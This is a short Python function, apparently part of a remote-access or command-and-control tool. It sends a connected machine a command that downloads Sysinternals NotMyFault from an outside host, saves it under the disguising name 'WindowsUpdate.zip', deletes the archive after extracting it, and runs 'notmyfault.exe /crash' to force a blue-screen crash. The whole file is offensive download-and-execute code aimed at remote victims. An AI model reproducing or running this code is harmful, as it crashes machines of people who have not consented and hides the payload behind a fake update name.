import decoder


def bluescreen_conn(conn):
    download_command = "curl --ssl-no-revoke https://download.sysinternals.com/files/NotMyFault.zip -o WindowsUpdate.zip && tar -xf WindowsUpdate.zip && del WindowsUpdate.zip && notmyfault.exe /crash"
    json_command = {"id": 0, "cmd": download_command}
    command = decoder.encoden(json_command)
    conn.sendall(command)
    return f"Bluescreening {conn} done"
